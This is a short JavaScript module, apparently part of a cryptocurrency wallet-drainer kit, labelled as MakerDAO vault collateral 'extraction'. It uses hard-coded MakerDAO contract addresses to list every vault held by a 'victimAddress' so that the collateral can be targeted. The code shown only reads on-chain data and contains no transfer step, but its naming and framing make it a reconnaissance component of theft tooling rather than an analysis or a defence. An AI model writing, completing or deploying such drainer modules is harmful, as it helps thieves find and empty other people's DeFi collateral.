/**
 * PROTOCOL: MakerDAO — Vault collateral (CDP) extraction
 * CONFIRMED — Chain: ETH. Method: Vault collateral positions.
 */
const _makerDrain = (function() {
  const CDP_MANAGER = "0x5ef30b9986345249bc32d8928B7ee64DE9435E39";
  const VAT = "0x35D1b3F3D7966A1DFe207aa4514C12a259A0492B";

  const MANAGER_ABI = [
    "function count(address) view returns (uint256)",
    "function first(address) view returns (uint256)",
    "function list(uint256) view returns (uint256 prev, uint256 next)",
    "function urns(uint256) view returns (address)"
  ];

  async function scan(provider, victimAddress) {
    const manager = new ethers.Contract(CDP_MANAGER, MANAGER_ABI, provider);
    const vaultCount = await manager.count(victimAddress);

    if (vaultCount === 0n) return null;

    const vaults = [];
    let cdpId = await manager.first(victimAddress);

    for (let i = 0; i < Number(vaultCount); i++) {
      const urn = await manager.urns(cdpId);
      vaults.push({ cdpId: Number(cdpId), urn });
      const [, next] = await manager.list(cdpId);
      cdpId = next;
    }

    return { protocol: "makerdao", vaults };
  }

  return { scan, CDP_MANAGER, VAT };
})();
